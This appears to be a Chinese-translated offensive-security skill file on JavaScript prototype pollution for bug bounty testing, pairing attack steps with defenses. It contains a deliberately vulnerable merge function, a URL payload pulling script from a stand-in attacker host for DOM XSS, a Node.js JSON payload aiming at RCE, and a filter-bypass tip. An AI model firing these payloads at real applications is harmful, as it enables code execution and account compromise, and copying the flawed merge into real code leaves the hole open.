---
name: javascript-prototype-pollution
title: JavaScript 原型污染
description: 识别并利用 JavaScript 应用中的原型污染漏洞，通过操纵核心 Object 原型，实现客户端跨站脚本（XSS）、绕过认证，或在 Node.js 服务器上执行远程代码（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [javascript, prototype-pollution, xss, rce, bug-hunting, nodejs, web-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/javascript-prototype-pollution/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# JavaScript 原型污染

## 使用场景
- 在审计执行复杂对象赋值、深度合并或克隆的 JavaScript 密集型应用（前端 SPA 或服务端 Node.js）时（例如使用 Lodash、jQuery 等库或自定义合并函数）。
- 用于将看似不可利用的逻辑缺陷升级为严重漏洞，例如客户端的 DOM XSS 或后端服务器的 RCE。
- 当应用直接将 JSON 或 URL 查询流解析为对象，而未妥善净化 `__proto__` 等高度敏感的键时。


## 前置条件
- 漏洞赏金项目授权的范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解原型污染（概念）

```javascript
# 概念：在 JavaScript 中，几乎所有东西都是 Object。对象从它们的 `prototype` 继承属性。
# 根原型可通过神奇的 `__proto__` 属性（或 `constructor.prototype`）访问。
# 如果攻击者能向 `Object.prototype` 注入属性，那么应用中没有显式定义该属性的
# 所有对象都会全局继承这些属性。

# 无害的对象创建：
let myObj = {}; 
console.log(myObj.isAdmin); // undefined

# 污染：
Object.prototype.isAdmin = true;

# 影响：
let newObj = {};
console.log(newObj.isAdmin); // true!（应用已被全局污染）
```

### 阶段 2：识别注入汇聚点

```javascript
# 在源代码中寻找用户输入被递归合并到已有对象中的易受攻击模式。
# 常见的易受攻击函数：`merge()`、`clone()`、`extend()`、`update()`。

# 一个存在漏洞的递归合并函数示例：
function merge(target, source) {
    for (let key in source) {
        if (typeof source[key] === 'object' && typeof target[key] === 'object') {
            merge(target[key], source[key]);
        } else {
            target[key] = source[key]; // <--- 缺陷所在：它允许 key === '__proto__'
        }
    }
    return target;
}
```

### 阶段 3：客户端利用（DOM XSS）

```javascript
# 概念：寻找一个"利用小工具（gadget）"—— 一段合法的应用代码，
# 当某个先前未定义的属性通过原型污染被突然定义时，它的行为会变得危险。

# 应用代码中的 Gadget 示例：
# let config = { timeout: 5000 };
# if (config.scriptSrc) {
#    let script = document.createElement('script');
#    script.src = config.scriptSrc; // 执行外部脚本！
#    document.body.appendChild(script);
# }

# 1. Payload 构造：URL 参数注入
# 向受害者发送链接：
# https://target.com/?__proto__[scriptSrc]=https://attacker.com/evil.js

# 2. 执行：
# 当应用解析 URL 并运行存在漏洞的 `merge` 函数时，`config.scriptSrc` 会继承
# 恶意 URL，导致基于 DOM 的 XSS。
```

### 阶段 4：服务端利用（Node.js RCE）

```bash
# 概念：如果 Node.js 后端合并攻击者控制的 JSON，我们就能污染服务器的全局原型。
# Node.js 的进程执行函数（如 `child_process.spawn` 或 `exec`）使用配置对象，
# 这些对象会检查特定属性（例如 `shell`、`env`）。如果开发者未定义这些属性，
# 它们就可能从被污染的原型中继承，从而导致 RCE。

# 1. 通过 API 发送的 JSON Payload（例如 POST /api/updateProfile）
{
    "user_id": 1234,
    "__proto__": {
        "env": {
            "NODE_OPTIONS": "--require /proc/self/environ"
        },
        "shell": true
    }
}

# 2. 后端代码中的 Gadget
# const { exec } = require('child_process');
# exec('ping 8.8.8.8', {}); // 继承了被污染的 'env' 与 'shell'，导致环境变量注入！
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[识别处理用户输入的对象合并/克隆操作] --> B[通过注入 `__proto__[test]=1` 测试污染]
    B --> C{检查 `Object.prototype.test`}
    C -->|等于 1| D[原型污染已确认！]
    C -->|未定义| E[存在过滤器或不受影响。尝试用 `constructor[prototype][test]=1` 绕过]
    D --> F{是客户端还是服务端？}
    F -->|客户端| G[在 JavaScript 中搜索 DOM XSS Gadget（如 innerHTML、默认脚本源）]
    F -->|服务端| H[搜索 Node.js RCE Gadget（child_process、模板引擎编译）]
    G --> I[执行存储型/反射型 DOM XSS]
    H --> J[获得后端远程代码执行]
```


## 🔵 蓝队检测与防御
- **安全的对象赋值**：最健壮的防御是绝不要盲目将用户输入解析为对象键。使用 `Map` 对象替代标准对象来存储用户赋值的任意键值对。或者，在将对象用作通用字典之前，使用 `Object.create(null)` 实例化无原型对象。
- **输入校验与净化**：在任何递归赋值或合并对象属性的函数中，显式过滤掉 `__proto__`、`constructor` 与 `prototype` 这类键。对所有传入的 JSON Payload 实施严格的模式校验（使用 Zod 或 Joi 等工具），可从根本上通过拒绝意外键来缓解该问题。
- **软件成分分析（SCA）**：现代库已在很大程度上修补了这些漏洞。定期运行 `npm audit` 等工具，并将工具库（如 Lodash、jQuery）更新到明确缓解递归原型赋值的版本。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 原型（Prototype） | JavaScript 中的基础继承模型，对象从父原型对象动态继承方法与属性 |
| `__proto__` | 一个神奇的访问器属性，直接指向对象的父原型，从而支持动态操纵 |
| Gadget（利用小工具） | 现存的合法应用代码，只有当某个意外变量通过全局原型污染被初始化时，才会执行危险动作（例如执行脚本） |


## 输出格式
```
JavaScript 原型污染 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[Prototype Pollution](https://portswigger.net/web-security/prototype-pollution)
- OWASP：[Prototype Pollution Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html)
- Node.js Security Working Group：[Prototype Pollution in Node.js](https://nodejs.org/en/blog/vulnerability/february-2023-security-releases)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/javascript-prototype-pollution/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
